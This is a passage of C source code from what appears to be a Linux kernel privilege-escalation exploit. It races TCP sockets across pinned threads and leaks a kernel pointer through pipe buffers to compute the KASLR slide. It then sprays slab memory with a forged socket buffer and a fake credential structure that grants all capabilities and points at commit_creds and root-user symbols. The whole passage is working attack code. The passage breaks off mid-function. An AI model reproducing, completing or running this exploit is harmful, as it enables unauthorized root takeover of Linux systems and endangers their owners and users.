		goto malformed;
	return program;

malformed:
	free(program);
	errno = EINVAL;
	return NULL;
}

static int distinct_make_victim(const struct sock_filter *filter,
				uint16_t port,
				struct sockaddr_in6 *bound_address)
{
	struct sockaddr_in6 address;
	socklen_t length = sizeof(*bound_address);
	int fd;
	int saved;
	int one = 1;
	int zero = 0;
	int timeout_ms = DISTINCT_RETAIN_TIMEOUT_MS;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)) != 0) {
		saved = errno;
		goto failure;
	}
	memset(&address, 0, sizeof(address));
	address.sin6_family = AF_INET6;
	address.sin6_port = htons(port);
	address.sin6_addr = in6addr_any;
	if (bind(fd, (struct sockaddr *)&address, sizeof(address)) != 0 ||
	    listen(fd, 16) != 0) {
		saved = errno;
		goto failure;
	}
	saved = attach_hot_filter(fd, filter);
	if (saved != 0)
		goto failure;
	if (getsockname(fd, (struct sockaddr *)bound_address, &length) != 0) {
		saved = errno;
		goto failure;
	}
	bound_address->sin6_addr = in6addr_loopback;
	return fd;

failure:
	close(fd);
	return -saved;
}

static int distinct_make_q(uint16_t port,
			   struct sockaddr_in6 *bound_address)
{
	socklen_t length = sizeof(*bound_address);
	int fd;
	int one = 1;
	int timeout_ms = DISTINCT_RETAIN_TIMEOUT_MS;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)) != 0) {
		int saved = errno;

		close(fd);
		return -saved;
	}
	memset(bound_address, 0, sizeof(*bound_address));
	bound_address->sin6_family = AF_INET6;
	bound_address->sin6_port = htons(port);
	bound_address->sin6_addr = in6addr_loopback;
	if (bind(fd, (struct sockaddr *)bound_address,
		 sizeof(*bound_address)) != 0 ||
	    getsockname(fd, (struct sockaddr *)bound_address, &length) != 0) {
		int saved = errno;

		close(fd);
		return -saved;
	}
	return fd;
}

static void distinct_old_init(struct distinct_old_arg *argument,
			      uint16_t port, int cpu)
{
	memset(argument, 0, sizeof(*argument));
	atomic_init(&argument->ready, 0);
	atomic_init(&argument->go, 0);
	atomic_init(&argument->cancel, 0);
	atomic_init(&argument->armed, 0);
	atomic_init(&argument->done, 0);
	atomic_init(&argument->error, 0);
	argument->port = port;
	argument->cpu = cpu;
	argument->fd = -1;
}

static void *distinct_old_thread(void *opaque)
{
	struct distinct_old_arg *argument = opaque;
	struct sockaddr_in6 address;
	int error_number;

	(void)pthread_setname_np(pthread_self(), "distinct-old");
	error_number = pin_current_thread(argument->cpu);
	if (error_number != 0)
		goto failure;
	memset(&address, 0, sizeof(address));
	address.sin6_family = AF_INET6;
	address.sin6_addr = in6addr_loopback;
	address.sin6_port = htons(argument->port);
	argument->fd = socket(AF_INET6,
			      SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (argument->fd < 0) {
		error_number = errno;
		goto failure;
	}
	error_number = set_integer_option(argument->fd, IPPROTO_TCP,
					  TCP_NODELAY, 1);
	if (error_number != 0)
		goto failure;
	error_number = connect_until(argument->fd, (struct sockaddr *)&address,
				     sizeof(address),
				     deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (error_number != 0)
		goto failure;
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	while (atomic_load_explicit(&argument->go, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&argument->cancel,
					 memory_order_relaxed) != 0 || stopping()) {
			error_number = ECANCELED;
			goto failure;
		}
		cpu_relax_local();
	}
	if (atomic_load_explicit(&argument->cancel,
				 memory_order_acquire) != 0) {
		error_number = ECANCELED;
		goto failure;
	}
	atomic_store_explicit(&argument->armed, 1, memory_order_release);
	error_number = send_once(argument->fd, "P", 1);
	if (error_number != 0)
		atomic_store_explicit(&argument->error, error_number,
				      memory_order_release);
	atomic_store_explicit(&argument->done, 1, memory_order_release);
	return NULL;

failure:
	atomic_store_explicit(&argument->error,
			      error_number != 0 ? error_number : EIO,
			      memory_order_release);
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	atomic_store_explicit(&argument->armed, 1, memory_order_release);
	atomic_store_explicit(&argument->done, 1, memory_order_release);
	return NULL;
}

static void distinct_lane_init(struct distinct_dual_lane *lane, int fd,
			       int cpu, bool sender,
			       const struct sockaddr_in6 *destination,
			       struct distinct_old_arg *old)
{
	memset(lane, 0, sizeof(*lane));
	atomic_init(&lane->ready, 0);
	atomic_init(&lane->go, 0);
	atomic_init(&lane->cancel, 0);
	atomic_init(&lane->done, 0);
	lane->fd = fd;
	lane->cpu = cpu;
	lane->sender = sender;
	lane->destination = *destination;
	lane->old = old;
	lane->early_l = -1;
	lane->early_v = -1;
	lane->late_l = -1;
	lane->late_v = -1;
}

static void distinct_sample_v(struct distinct_dual_lane *lane, ssize_t sent,
			      bool early)
{
	if (early)
		lane->early_v = sent;
	else
		lane->late_v = sent;
	if (sent != (ssize_t)OOO_LEN)
		return;
	lane->v_done = true;
	lane->l_before_v = lane->l_done;
	lane->peer_inflight_at_v =
		atomic_load_explicit(&lane->old->done,
				     memory_order_acquire) == 0;
	lane->peer_inflight_sampled = true;
}

static int distinct_lane_connect_until(int fd,
				       const struct sockaddr *address,
				       socklen_t address_length,
				       uint64_t deadline_ns)
{
	unsigned int fast_attempts = 0;

	for (;;) {
		int result = connect(fd, address, address_length);

		if (result == 0 || (result < 0 && errno == EISCONN))
			return 0;
		if (result < 0 && errno != EINPROGRESS && errno != EALREADY &&
		    errno != EINTR)
			return errno;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		if (fast_attempts >= DISTINCT_FAST_CONNECTS)
			break;
		fast_attempts++;
		cpu_relax_local();
	}

	for (;;) {
		struct pollfd descriptor = { .fd = fd, .events = POLLOUT };
		uint64_t now = monotonic_ns();
		uint64_t remaining_ns;
		int timeout_ms;
		int result;
		int socket_error = 0;
		socklen_t error_length = sizeof(socket_error);

		if (interrupted != 0 || now >= deadline_ns)
			return ETIMEDOUT;
		remaining_ns = deadline_ns - now;
		timeout_ms = (int)((remaining_ns + UINT64_C(999999)) /
				   UINT64_C(1000000));
		if (timeout_ms < 1)
			timeout_ms = 1;
		result = poll(&descriptor, 1, timeout_ms);
		if (result < 0) {
			if (errno == EINTR)
				continue;
			return errno;
		}
		if (result == 0)
			return ETIMEDOUT;
		if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &socket_error,
			       &error_length) != 0)
			return errno;
		return socket_error;
	}
}

static void *distinct_dual_thread(void *opaque)
{
	struct distinct_dual_lane *lane = opaque;
	unsigned char lost[LOST_LEN];
	unsigned char victim_data[OOO_LEN];
	int result;
	int saved;

	(void)pthread_setname_np(pthread_self(),
				lane->sender ? "distinct-q" : "distinct-v");
	lane->final_error = pin_current_thread(lane->cpu);
	if (lane->final_error != 0)
		goto out;
	memset(lost, 'L', sizeof(lost));
	memset(victim_data, 'V', sizeof(victim_data));
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	while (atomic_load_explicit(&lane->go, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&lane->cancel,
					 memory_order_relaxed) != 0 || stopping()) {
			lane->final_error = ECANCELED;
			goto out;
		}
		cpu_relax_local();
	}
	if (atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0) {
		lane->final_error = ECANCELED;
		goto out;
	}
	while (!stopping() && monotonic_ns() < lane->start_ns)
		cpu_relax_local();
	lane->connect_start_ns = monotonic_ns();
	result = connect(lane->fd,
			 (const struct sockaddr *)&lane->destination,
			 sizeof(lane->destination));
	saved = result == 0 ? 0 : errno;
	lane->connect_return_ns = monotonic_ns();
	lane->first_connect_errno = saved;
	if (result != 0 && saved != EINPROGRESS && saved != EALREADY &&
	    saved != EINTR && saved != EISCONN) {
		lane->final_error = saved;
		goto out;
	}
	if (lane->sender) {
		lane->early_l = send(lane->fd, lost, sizeof(lost),
				     MSG_DONTWAIT | MSG_NOSIGNAL);
		lane->l_done = lane->early_l == (ssize_t)sizeof(lost);
		distinct_sample_v(lane,
			send(lane->fd, victim_data, sizeof(victim_data),
			     MSG_DONTWAIT | MSG_NOSIGNAL), true);
	}
	lane->final_error = distinct_lane_connect_until(
		lane->fd, (const struct sockaddr *)&lane->destination,
		sizeof(lane->destination), lane->deadline_ns);
	if (lane->final_error != 0)
		goto out;
	lane->connected_ns = monotonic_ns();
	if (lane->sender && !lane->l_done) {
		lane->late_l = send(lane->fd, lost, sizeof(lost),
				    MSG_DONTWAIT | MSG_NOSIGNAL);
		lane->l_done = lane->late_l == (ssize_t)sizeof(lost);
	}
	if (lane->sender && lane->l_done && !lane->v_done)
		distinct_sample_v(lane,
			send(lane->fd, victim_data, sizeof(victim_data),
			     MSG_DONTWAIT | MSG_NOSIGNAL), false);
	if (lane->sender && (!lane->l_done || !lane->v_done))
		lane->final_error = errno != 0 ? errno : EIO;

out:
	atomic_store_explicit(&lane->ready, 1, memory_order_release);
	atomic_store_explicit(&lane->done, 1, memory_order_release);
	return NULL;
}

static bool distinct_wait_lanes(struct distinct_dual_lane *v_lane,
				struct distinct_dual_lane *q_lane,
				atomic_int *field_v, atomic_int *field_q,
				uint64_t deadline_ns)
{
	while (atomic_load_explicit(field_v, memory_order_acquire) == 0 ||
	       atomic_load_explicit(field_q, memory_order_acquire) == 0) {
		(void)v_lane;
		(void)q_lane;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return false;
		cpu_relax_local();
	}
	return true;
}

static int distinct_run_dual_race(const struct distinct_config *config,
				  const struct sock_filter *filter,
				  int old_cpu, int morph_cpu, int v_cpu,
				  int q_cpu,
				  struct distinct_race_result *result)
{
	unsigned int attempt;

	memset(result, 0, sizeof(*result));
	result->victim_fd = -1;
	result->q_fd = -1;
	result->old_fd = -1;
	for (attempt = 1; attempt <= config->attempts && !stopping(); attempt++) {
		struct sockaddr_in6 victim_address;
		struct sockaddr_in6 q_address;
		struct sockaddr unspecified = { .sa_family = AF_UNSPEC };
		struct distinct_old_arg old;
		struct distinct_dual_lane v_lane;
		struct distinct_dual_lane q_lane;
		pthread_t old_thread_id;
		pthread_t v_thread_id;
		pthread_t q_thread_id;
		uint64_t start_ns;
		uint64_t deadline_ns;
		unsigned int victim_ooo = 0;
		unsigned int victim_ooo_after = 0;
		unsigned int victim_rmem = UINT_MAX;
		unsigned int victim_backlog = UINT_MAX;
		int victim_fd = -1;
		int q_fd = -1;
		int info_error = 0;
		int post_info_error = 0;
		int rmem_error = 0;
		int thread_error;
		bool old_started = false;
		bool v_started = false;
		bool q_started = false;
		bool old_joined = false;
		bool v_joined = false;
		bool q_joined = false;
		bool lanes_ready = false;
		bool lanes_done = false;
		bool morphed = false;
		bool candidate_gate;
		bool root_gate;
		bool usable_gate;
		bool connected;
		uint16_t victim_port = (uint16_t)(DISTINCT_BASE_PORT + config->port_offset +
						   attempt - 1U);
		uint16_t q_port = (uint16_t)(DISTINCT_BASE_PORT +
						DISTINCT_PORT_GAP + config->port_offset +
						attempt - 1U);

		if (pin_current_thread(morph_cpu) != 0)
			return EINVAL;
		victim_fd = distinct_make_victim(filter, victim_port,
						 &victim_address);
		if (victim_fd < 0) {
			info_error = -victim_fd;
			victim_fd = -1;
			goto safe_round_done;
		}
		q_fd = distinct_make_q(q_port, &q_address);
		if (q_fd < 0) {
			info_error = -q_fd;
			q_fd = -1;
			goto safe_round_done;
		}
		distinct_old_init(&old, ntohs(victim_address.sin6_port), old_cpu);
		distinct_lane_init(&v_lane, victim_fd, v_cpu, false, &q_address,
				   &old);
		distinct_lane_init(&q_lane, q_fd, q_cpu, true, &victim_address,
				   &old);
		thread_error = pthread_create(&v_thread_id, NULL,
					      distinct_dual_thread, &v_lane);
		if (thread_error != 0) {
			info_error = thread_error;
			goto safe_round_done;
		}
		v_started = true;
		thread_error = pthread_create(&q_thread_id, NULL,
					      distinct_dual_thread, &q_lane);
		if (thread_error != 0) {
			info_error = thread_error;
			goto safe_round_done;
		}
		q_started = true;
		lanes_ready = distinct_wait_lanes(
			&v_lane, &q_lane, &v_lane.ready, &q_lane.ready,
			deadline_after_ms(BARRIER_TIMEOUT_MS));
		if (!lanes_ready) {
			info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		thread_error = pthread_create(&old_thread_id, NULL,
					      distinct_old_thread, &old);
		if (thread_error != 0) {
			info_error = thread_error;
			goto safe_round_done;
		}
		old_started = true;
		if (!distinct_wait_nonzero(&old.ready,
					   deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
		    atomic_load_explicit(&old.error, memory_order_acquire) != 0) {
			info_error = atomic_load_explicit(&old.error,
						  memory_order_acquire);
			if (info_error == 0)
				info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		atomic_store_explicit(&old.go, 1, memory_order_release);
		if (!distinct_wait_nonzero(&old.armed,
					   deadline_after_ms(BARRIER_TIMEOUT_MS))) {
			info_error = ETIMEDOUT;
			goto safe_round_done;
		}
		busy_wait_us(config->delay_us);
		if (connect(victim_fd, &unspecified, sizeof(unspecified)) != 0) {
			info_error = errno;
			goto safe_round_done;
		}
		morphed = true;
		result->quarantine_required = true;
		start_ns = monotonic_ns() + config->lead_ns;
		deadline_ns = deadline_after_ms(CONNECT_TIMEOUT_MS);
		v_lane.start_ns = start_ns + config->v_lag_ns;
		q_lane.start_ns = start_ns + config->q_lag_ns;
		v_lane.deadline_ns = deadline_ns;
		q_lane.deadline_ns = deadline_ns;
		atomic_store_explicit(&v_lane.go, 1, memory_order_release);
		atomic_store_explicit(&q_lane.go, 1, memory_order_release);
		lanes_done = distinct_wait_lanes(
			&v_lane, &q_lane, &v_lane.done, &q_lane.done,
			deadline_ns);
		if (!lanes_done) {
			atomic_store_explicit(&v_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&q_lane.cancel, 1,
					      memory_order_release);
		}
		(void)pthread_join(v_thread_id, NULL);
		v_joined = true;
		(void)pthread_join(q_thread_id, NULL);
		q_joined = true;
		info_error = read_ooo_packets(victim_fd, &victim_ooo);
		candidate_gate = q_lane.v_done &&
			q_lane.peer_inflight_sampled &&
			q_lane.peer_inflight_at_v && victim_ooo != 0U;
		connected = v_lane.final_error == 0 && q_lane.final_error == 0;
		usable_gate = candidate_gate && connected && q_lane.l_before_v;
		if (usable_gate) {
			int shield_error = set_integer_option(
				victim_fd, IPPROTO_IPV6, IPV6_MINHOPCOUNT, 200);

			if (shield_error != 0)
				distinct_quarantine(
					"IPv6 reset shield failed after candidate gate",
					false);
			if (!distinct_wait_nonzero(
					&old.done,
					deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
			    atomic_load_explicit(&old.error,
						 memory_order_acquire) != 0)
				distinct_quarantine(
					"old child-purge completion failed", false);
			(void)pthread_join(old_thread_id, NULL);
			old_joined = true;
			post_info_error = read_ooo_packets(victim_fd,
							   &victim_ooo_after);
			rmem_error = read_socket_meminfo(victim_fd, &victim_rmem,
							 &victim_backlog);
		}
		root_gate = usable_gate && post_info_error == 0 &&
			victim_ooo_after != 0U && rmem_error == 0 &&
			victim_rmem == 0U && victim_backlog == 0U;
		usable_gate = root_gate;
		if (!usable_gate) {
			goto safe_round_done;
		}

		result->hazardous = true;
		result->victim_fd = victim_fd;
		result->q_fd = q_fd;
		result->old_fd = old.fd;
		result->attempt = attempt;
		result->victim_ooo = victim_ooo;
		return 0;

safe_round_done:
		if (v_started && !v_joined) {
			atomic_store_explicit(&v_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&v_lane.go, 1, memory_order_release);
			(void)pthread_join(v_thread_id, NULL);
		}
		if (q_started && !q_joined) {
			atomic_store_explicit(&q_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&q_lane.go, 1, memory_order_release);
			(void)pthread_join(q_thread_id, NULL);
		}
		if (old_started && !old_joined) {
			atomic_store_explicit(&old.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&old.go, 1, memory_order_release);
			(void)pthread_join(old_thread_id, NULL);
			old_joined = true;
		}
		if (morphed) {
			unsigned int held = result->held_count;

			if (held >= DISTINCT_MAX_ATTEMPTS)
				distinct_quarantine("retained-round array exhausted",
						    false);
			result->held[held].victim_fd = victim_fd;
			result->held[held].q_fd = q_fd;
			result->held[held].old_fd = old.fd;
			result->held_count = held + 1U;
			result->quarantine_required = true;
			victim_fd = -1;
			q_fd = -1;
			old.fd = -1;
			continue;
		}
		if (q_fd >= 0)
			close(q_fd);
		if (victim_fd >= 0)
			close(victim_fd);
		if (old_started && old.fd >= 0)
			close(old.fd);
	}
	return stopping() ? ETIMEDOUT : EAGAIN;
}

static bool distinct_validate_slide(uint64_t leaked_ops, uint64_t *slide)
{
	uint64_t displacement;

	if (g_uar_profile == NULL ||
	    leaked_ops < g_uar_profile->anon_pipe_buf_ops)
		return false;
	displacement = leaked_ops - g_uar_profile->anon_pipe_buf_ops;
	if (displacement >= DISTINCT_KASLR_MAX ||
	    (displacement & (DISTINCT_KASLR_ALIGN - 1U)) != 0)
		return false;
	*slide = displacement;
	return true;
}

static _Noreturn void distinct_quarantine(const char *reason, bool success)
{
	alarm(0);
	fprintf(success ? stdout : stderr,
		"QUARANTINE success=%u reason=%s\n",
		success ? 1U : 0U, reason);
	fflush(stderr);
	_exit(success ? 0 : 1);
}


#define FULL_LEAK_MAX_STAGES 8U
#define FULL_FINAL_MAX_STAGES 5U
#define FULL_GATE_ATTEMPTS_PER_STAGE 1U
#define FULL_GUARD_COUNT 1648U
#define FULL_PRE_GUARD_COUNT 1008U
#define FULL_FIRST_DRAIN_COUNT 448U
#define FULL_RECLAIM_CPU_COUNT 4U
#define FULL_RECLAIM_GUARDS_PER_CPU 140U
#define FULL_REMOTE_KICK_GUARDS_PER_CPU 65U
#define FULL_LOCAL_TAIL_GUARDS_PER_CPU 75U
#define FULL_DEFER_SETTLE_US 1000U
#define FULL_GUARD_BITMAP_WORDS ((FULL_GUARD_COUNT + 63U) / 64U)
#define FULL_SPRAY_MAX 1232U
#define FULL_SPRAY_PER_CPU 308U
#define FULL_SPRAY_SOURCES 30U
#define FULL_SPRAY_OBJ_SIZE 504U
#define FULL_LEAK_LOST_SIZE 80U
#define FULL_LEAK_PIPE_COUNT 384U
#define FULL_LEAK_PIPE_SIZE 65536U
#define FULL_PIPE_FILL_LEN FULL_LEAK_PIPE_SIZE

static const unsigned int full_leak_delay_us[FULL_LEAK_MAX_STAGES] = {
	8U, 7U, 6U, 5U, 4U, 9U, 10U, 3U
};

/* Link-time symbols come from g_uar_profile (per-kernel table). */
#define FULL_FAKE_OFFSET 240U
#define FULL_FAKE_DESTRUCTOR 96U
#define FULL_FAKE_FCLONE_BYTE 126U
#define FULL_FAKE_USERS 228U
#define FULL_FAKE_FCLONE_REF 480U

struct full_socket_pair {
	int tx;
	int rx;
};

struct full_spray_image {
	unsigned char obj[FULL_SPRAY_OBJ_SIZE];
};

struct full_leak_stage {
	struct pair aux;
	struct distinct_aux_arg aux_argument;
	struct distinct_race_result race;
	pthread_t aux_thread;
	int (*pipes)[2];
	unsigned int pipes_made;
	unsigned int pipes_resized;
	unsigned int pipes_filled;
	unsigned int pipes_retired;
	bool aux_started;
	bool aux_joined;
	bool gate;
	bool candidate_valid;
};

struct full_exploit_stage {
	struct full_socket_pair *guards;
	struct distinct_race_result race;
	int spray_fds[FULL_SPRAY_MAX];
	int listener;
	unsigned int pairs_made;
	unsigned int spray_made;
	bool pre_armed;
	bool gate;
	bool post_armed;
	bool q_freed;
	bool guards_drained;
	bool sprayed;
	bool stale_purged;
};

_Static_assert(FULL_PRE_GUARD_COUNT < FULL_GUARD_COUNT,
	       "pre-guard split must leave tail guards");
_Static_assert(FULL_LEAK_MAX_STAGES + FULL_FINAL_MAX_STAGES ==
	       DISTINCT_FULL_PORT_SLOTS,
	       "leak and final stages must own disjoint port slots");
_Static_assert(FULL_GATE_ATTEMPTS_PER_STAGE <= DISTINCT_MAX_ATTEMPTS,
	       "per-stage gate attempts must fit retained-round storage");
_Static_assert(FULL_FIRST_DRAIN_COUNT < FULL_GUARD_COUNT,
	       "first drain must leave a second drain");
_Static_assert(FULL_FIRST_DRAIN_COUNT +
	       FULL_RECLAIM_CPU_COUNT * FULL_RECLAIM_GUARDS_PER_CPU ==
	       FULL_PRE_GUARD_COUNT,
	       "pre-guard tail must cover all reclaim CPUs");
_Static_assert(FULL_REMOTE_KICK_GUARDS_PER_CPU +
	       FULL_LOCAL_TAIL_GUARDS_PER_CPU ==
	       FULL_RECLAIM_GUARDS_PER_CPU,
	       "remote kick and local tail must cover each CPU reservation");
_Static_assert(FULL_RECLAIM_CPU_COUNT * FULL_SPRAY_PER_CPU <=
	       FULL_SPRAY_MAX,
	       "spray sockets must fit the static array");
_Static_assert(FULL_FAKE_FCLONE_REF + 4U <= FULL_SPRAY_OBJ_SIZE,
	       "fake skb/fclone fields must fit in the spray object");
_Static_assert(FULL_FAKE_OFFSET + FULL_FAKE_USERS + 4U <=
	       FULL_SPRAY_OBJ_SIZE,
	       "fake skb users field must fit");
_Static_assert(FULL_FAKE_OFFSET + 160U + 8U <= FULL_SPRAY_OBJ_SIZE,
	       "fake cred tail must fit");

static void full_init_race_result(struct distinct_race_result *race)
{
	memset(race, 0, sizeof(*race));
	race->victim_fd = -1;
	race->q_fd = -1;
	race->old_fd = -1;
}

static void full_init_leak_stage(struct full_leak_stage *stage)
{
	memset(stage, 0, sizeof(*stage));
	stage->aux.tx = -1;
	stage->aux.rx = -1;
	full_init_race_result(&stage->race);
	atomic_init(&stage->aux_argument.ready, 0);
	atomic_init(&stage->aux_argument.phase, 0);
	atomic_init(&stage->aux_argument.b_done, 0);
	atomic_init(&stage->aux_argument.release, 0);
	atomic_init(&stage->aux_argument.error, 0);
	stage->aux_argument.pair = &stage->aux;
}

static void full_init_exploit_stage(struct full_exploit_stage *stage)
{
	unsigned int i;

	memset(stage, 0, sizeof(*stage));
	stage->listener = -1;
	full_init_race_result(&stage->race);
	for (i = 0; i < FULL_SPRAY_MAX; i++)
		stage->spray_fds[i] = -1;
}

static uint16_t full_stage_port_offset(bool final_stage, unsigned int index)
{
	unsigned int slot = final_stage ? index + FULL_LEAK_MAX_STAGES : index;

	return (uint16_t)(slot * 32U);
}

static void *full_leak_aux_thread(void *opaque)
{
	struct distinct_aux_arg *argument = opaque;
	unsigned char lost[FULL_LEAK_LOST_SIZE];
	unsigned char behind[OOO_LEN];
	unsigned char byte;
	int error_number;
	int phase;

	(void)pthread_setname_np(pthread_self(), "full-leak-aux");
	error_number = pin_current_thread(argument->cpu);
	if (error_number != 0)
		goto preparation_failure;
	memset(lost, 'L', sizeof(lost));
	memset(behind, 'B', sizeof(behind));
	error_number = send_once(argument->pair->tx, lost, sizeof(lost));
	if (error_number != 0)
		goto preparation_failure;
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	for (;;) {
		phase = atomic_load_explicit(&argument->phase,
					     memory_order_acquire);
		if (phase != 0)
			break;
		if (stopping()) {
			error_number = ETIMEDOUT;
			goto preparation_failure;
		}
		(void)distinct_futex_wait(&argument->phase, 0);
	}
	if (phase < 0) {
		atomic_store_explicit(&argument->b_done, 1,
				      memory_order_release);
		return NULL;
	}
	error_number = send_once(argument->pair->tx, behind, sizeof(behind));
	if (error_number == 0)
		(void)recv(argument->pair->rx, &byte, sizeof(byte),
			   MSG_PEEK | MSG_DONTWAIT);
	else
		atomic_store_explicit(&argument->error, error_number,
				      memory_order_release);
	atomic_store_explicit(&argument->b_done, 1, memory_order_release);
	while (atomic_load_explicit(&argument->release,
				    memory_order_acquire) == 0)
		(void)distinct_futex_wait(&argument->release, 0);
	return NULL;

preparation_failure:
	atomic_store_explicit(&argument->error,
			      error_number != 0 ? error_number : EIO,
			      memory_order_release);
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	atomic_store_explicit(&argument->b_done, 1, memory_order_release);
	return NULL;
}

static unsigned int full_resize_leak_pipes(int (*pipes)[2],
					   unsigned int made)
{
	unsigned int resized = 0;
	unsigned int i;

	for (i = 0; i < made && !stopping(); i++) {
		int size = fcntl(pipes[i][1], F_SETPIPE_SZ,
				 FULL_LEAK_PIPE_SIZE);

		if (size != FULL_LEAK_PIPE_SIZE)
			break;
		resized++;
	}
	return resized;
}

static unsigned int full_retire_failed_leak_pipes(int (*pipes)[2],
						  unsigned int made)
{
	(void)pipes;
	/* The rings are full; shrinking them would fail with EBUSY. They are
	 * closed immediately afterwards, which frees the arrays anyway. */
	return made;
}

static unsigned int full_close_retired_leak_pipes(
	struct full_leak_stage *stage)
{
	unsigned int closed = 0;
	unsigned int i;
	unsigned int endpoint;

	for (i = 0; i < stage->pipes_made; i++) {
		for (endpoint = 0; endpoint < 2U; endpoint++) {
			if (stage->pipes[i][endpoint] < 0)
				continue;
			if (close(stage->pipes[i][endpoint]) != 0)
				distinct_quarantine("retired leak pipe close failed",
						    false);
			stage->pipes[i][endpoint] = -1;
			closed++;
		}
	}
	free(stage->pipes);
	stage->pipes = NULL;
	return closed;
}

static int full_scan_leak_payload(int descriptor, uint64_t *candidate)
{
	unsigned char data[OOO_LEN];
	uint64_t word;
	uint64_t slide;
	ssize_t received;
	size_t offset;

	memset(data, 0, sizeof(data));
	received = recv(descriptor, data, sizeof(data),
			MSG_PEEK | MSG_DONTWAIT);
	if (received < 0)
		return errno;
	if (received < 24)
		return ENODATA;
	for (offset = 0; offset + sizeof(word) <= (size_t)received;
	     offset++) {
		memcpy(&word, data + offset, sizeof(word));
		if (distinct_validate_slide(word, &slide)) {
			*candidate = word;
			return 0;
		}
	}
	return ENODATA;
}

static bool full_add_slide(uint64_t base, uint64_t slide, uint64_t *value)
{
	if (slide >= DISTINCT_KASLR_MAX || UINT64_MAX - base < slide)
		return false;
	*value = base + slide;
	return (*value >> 48) == UINT64_C(0xffff);
}

static void full_put_u32(unsigned char *data, size_t offset, uint32_t value)
{
	if (offset + sizeof(value) > FULL_SPRAY_OBJ_SIZE)
		distinct_quarantine("fake u32 offset overflow", false);
	memcpy(data + offset, &value, sizeof(value));
}

static void full_put_u64(unsigned char *data, size_t offset, uint64_t value)
{
	if (offset + sizeof(value) > FULL_SPRAY_OBJ_SIZE)
		distinct_quarantine("fake u64 offset overflow", false);
	memcpy(data + offset, &value, sizeof(value));
}

static void full_build_fake_message(struct full_spray_image *message,
				    uint64_t slide)
{
	const size_t fake = FULL_FAKE_OFFSET;
	const uint64_t all_capabilities = UINT64_C(0x1ffffffffff);
	uint64_t commit_creds;
	uint64_t root_user;
	uint64_t init_user_ns;
	uint64_t init_ucounts;
	uint64_t init_groups;
	uint64_t security;

	if (g_uar_profile == NULL ||
	    !full_add_slide(g_uar_profile->commit_creds, slide, &commit_creds) ||
	    !full_add_slide(g_uar_profile->root_user, slide, &root_user) ||
	    !full_add_slide(g_uar_profile->init_user_ns, slide, &init_user_ns) ||
	    !full_add_slide(g_uar_profile->init_ucounts, slide, &init_ucounts) ||
	    !full_add_slide(g_uar_profile->init_groups, slide, &init_groups) ||
	    !full_add_slide(g_uar_profile->security, slide, &security))
		distinct_quarantine("signed symbol relocation overflow", false);

	memset(message, 0, sizeof(*message));

	/* Keep the fake cred alive forever: it lives inside a slab object, not
	 * cred_jar, and its LSM pointer points at .rodata. */
	full_put_u64(message->obj, fake + 0U, UINT64_C(0x7fffffff));
	full_put_u64(message->obj, fake + 56U, all_capabilities);
	full_put_u64(message->obj, fake + 64U, all_capabilities);
	full_put_u64(message->obj, fake + 72U, all_capabilities);
	full_put_u64(message->obj, fake + FULL_FAKE_DESTRUCTOR, commit_creds);
	full_put_u64(message->obj, fake + 128U, security);
	full_put_u64(message->obj, fake + 136U, root_user);
	full_put_u64(message->obj, fake + 144U, init_user_ns);
	full_put_u64(message->obj, fake + 152U, init_ucounts);
	full_put_u64(message->obj, fake + 160U, init_groups);
	message->obj[fake + FULL_FAKE_FCLONE_BYTE] = 2U << 2;
	full_put_u32(message->obj, fake + FULL_FAKE_USERS, 1U);
	full_put_u32(message->obj, 480U, 2U);
	full_put_u32(message->obj, 0U, FULL_SPRAY_SOURCES);
	full_put_u32(message->obj, 4U, FULL_SPRAY_SOURCES);
}

struct full_filter_req {
	uint32_t interface_index;
	uint32_t pad;
	struct sockaddr_storage group;
	uint32_t fmode;
	uint32_t numsrc;
	struct sockaddr_storage sources[FULL_SPRAY_SOURCES];
};

static unsigned char g_spray_group[16] = {
	0xff, 0x02, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0x01
};
static int g_spray_group_chosen;

static int full_lo_ifindex(void)
{
	static int cached = -1;
	int index;

	if (cached >= 0)
		return cached;
	index = (int)if_nametoindex("lo");
	cached = index;
	return index;
}

static int full_join_multicast(int fd)
{
	static const unsigned char groups[][16] = {
		{ 0xff, 0x02, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0x01 },
